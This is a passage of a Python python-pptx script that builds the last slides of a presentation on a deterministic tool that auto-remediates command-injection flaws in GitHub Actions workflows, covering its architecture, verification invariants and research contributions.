        top_strip = slide9.shapes.add_shape(MSO_SHAPE.RECTANGLE, x, y_pos, b_w, Inches(0.1))
        top_strip.fill.solid()
        top_strip.fill.fore_color.rgb = color
        top_strip.line.fill.background()
        
        tf_lyr = create_text_box(slide9, x + Inches(0.1), y_pos + Inches(0.3), b_w - Inches(0.2), b_h - Inches(0.4))
        p_t = tf_lyr.paragraphs[0]
        p_t.text = title
        p_t.font.name = FONT_TITLE
        p_t.font.size = Pt(13)
        p_t.font.bold = True
        p_t.font.color.rgb = TEXT_WHITE
        p_t.alignment = PP_ALIGN.CENTER
        
        p_d = tf_lyr.add_paragraph()
        p_d.text = desc
        p_d.font.name = FONT_BODY
        p_d.font.size = Pt(9)
        p_d.font.color.rgb = TEXT_SLATE
        p_d.space_before = Pt(8)
        p_d.alignment = PP_ALIGN.CENTER
        
        if i < len(system_steps) - 1:
            draw_arrow(slide9, x + b_w + Inches(0.02), y_pos + b_h/2, x + sp_x - Inches(0.02), y_pos + b_h/2, color=color)

    tf_bot = create_text_box(slide9, Inches(0.8), Inches(5.6), Inches(11.7), Inches(1.2))
    p_b = tf_bot.paragraphs[0]
    p_b.text = "Clean Orchestration Isolation: Decouples UI presentation from backend routing, ensuring a strict boundary between the user interface, orchestration API, compiler pipeline, and verification engine."
    p_b.font.name = FONT_BODY
    p_b.font.size = Pt(12)
    p_b.font.color.rgb = TEXT_SLATE

    # -------------------------------------------------------------
    # SLIDE 10: Stage 8 Verification Core (Shifts Down)
    # -------------------------------------------------------------
    slide10 = prs.slides.add_slide(slide_layout)
    set_slide_background(slide10)
    add_header(slide10, "Stage 8 Verification Engine Invariants", "VERIFIER CORNERSTONES")
    
    invariants = [
        ("✔  YAML Validity Check", "Verifies the remediated workflow file parses back to a valid YAML structure.", ACCENT_EMERALD),
        ("✔  Semantic Equivalence", "Ensures job steps, runner keys, default targets, and workflow actions remain identical.", ACCENT_EMERALD),
        ("✔  Comment & Layout Preservation", "Asserts comments, blank lines, indentation, quoting style, and key ordering match original formatting.", ACCENT_EMERALD),
        ("✔  Vulnerability Mitigation", "Guarantees no supported command injection sinks remain unpatched.", ACCENT_CYAN),
        ("✔  Deterministic Compilation", "Ensures identical inputs always produce identical outputs, enabling reproducible security remediation and simplifying code review.", ACCENT_CYAN),
        ("✔  CST Structural Consistency", "Validates that unmutated Concrete Syntax Tree nodes preserve their exact layout, comments, and in-memory structures.", ACCENT_AMBER)
    ]
    
    col_w = Inches(5.6)
    row_h = Inches(1.5)
    
    for i, (title, desc, color) in enumerate(invariants):
        col = i % 2
        row = i // 2
        
        x = Inches(0.8) + col * Inches(6.1)
        y = Inches(1.8) + row * Inches(1.8)
        
        draw_card(slide10, x, y, col_w, row_h)
        
        tf_inv = create_text_box(slide10, x + Inches(0.2), y + Inches(0.15), col_w - Inches(0.4), row_h - Inches(0.3))
        p_t = tf_inv.paragraphs[0]
        p_t.text = title
        p_t.font.name = FONT_TITLE
        p_t.font.size = Pt(14)
        p_t.font.bold = True
        p_t.font.color.rgb = color
        
        p_d = tf_inv.add_paragraph()
        p_d.text = desc
        p_d.font.name = FONT_BODY
        p_d.font.size = Pt(11)
        p_d.font.color.rgb = TEXT_SLATE
        p_d.space_before = Pt(6)

    # -------------------------------------------------------------
    # SLIDE 11: Conclusion & Research Contributions (Shifts Down)
    # -------------------------------------------------------------
    slide11 = prs.slides.add_slide(slide_layout)
    set_slide_background(slide11)
    add_header(slide11, "Conclusion & Research Contributions", "DEFENSE CONCLUSION")
    
    contributions = [
        ("Deterministic CST Compiler", "Preserves whitespace, formatting, and layout structure losslessly. Ensures no developer modifications are discarded.", ACCENT_CYAN),
        ("Auto-Remediation Model", "Eliminates command injection risks by separating commands from variables dynamically without functional regressions.", ACCENT_EMERALD),
        ("Conservative Safe Refusal", "Prioritizes safety guarantees above all, choosing to refuse transformation over executing unsafe patches.", ACCENT_AMBER)
    ]
    
    c_w = Inches(3.7)
    c_h = Inches(2.2)
    start_x = Inches(0.8)
    sp_x = Inches(4.0)
    y_pos = Inches(1.8)
    
    for i, (title, desc, color) in enumerate(contributions):
        x = start_x + i * sp_x
        draw_card(slide11, x, y_pos, c_w, c_h)
        
        tf_contrib = create_text_box(slide11, x + Inches(0.2), y_pos + Inches(0.2), c_w - Inches(0.4), c_h - Inches(0.4))
        p_t = tf_contrib.paragraphs[0]
        p_t.text = title
        p_t.font.name = FONT_TITLE
        p_t.font.size = Pt(16)
        p_t.font.bold = True
        p_t.font.color.rgb = color
        
        p_d = tf_contrib.add_paragraph()
        p_d.text = desc
        p_d.font.name = FONT_BODY
        p_d.font.size = Pt(11)
        p_d.font.color.rgb = TEXT_SLATE
        p_d.space_before = Pt(10)

    draw_card(slide11, Inches(0.8), Inches(4.4), Inches(11.7), Inches(2.2), fill_color=RGBColor(24, 30, 48), border_color=ACCENT_CYAN)
    tf_quote = create_text_box(slide11, Inches(1.1), Inches(4.6), Inches(11.1), Inches(1.8))
    
    pq = tf_quote.paragraphs[0]
    pq.text = "CORE DEFENSIVE THESIS"
    pq.font.name = FONT_BODY
    pq.font.size = Pt(11)
    pq.font.bold = True
    pq.font.color.rgb = ACCENT_CYAN
    
    pq2 = tf_quote.add_paragraph()
    pq2.text = "\"We don't simply detect vulnerabilities—we deterministically transform vulnerable GitHub Actions workflows into safer equivalents while preserving developer intent and refusing modifications whenever safety cannot be guaranteed.\""
    pq2.font.name = FONT_TITLE
    pq2.font.size = Pt(14)
    pq2.font.italic = True
    pq2.font.bold = True
    pq2.font.color.rgb = TEXT_WHITE
    pq2.space_before = Pt(8)
    pq2.alignment = PP_ALIGN.CENTER
    
    prs.save("Deterministic_CST_Auto_Remediation_V2.pptx")
    print("SUCCESS: Deterministic_CST_Auto_Remediation_V2.pptx generated successfully!")

if __name__ == "__main__":
    main()
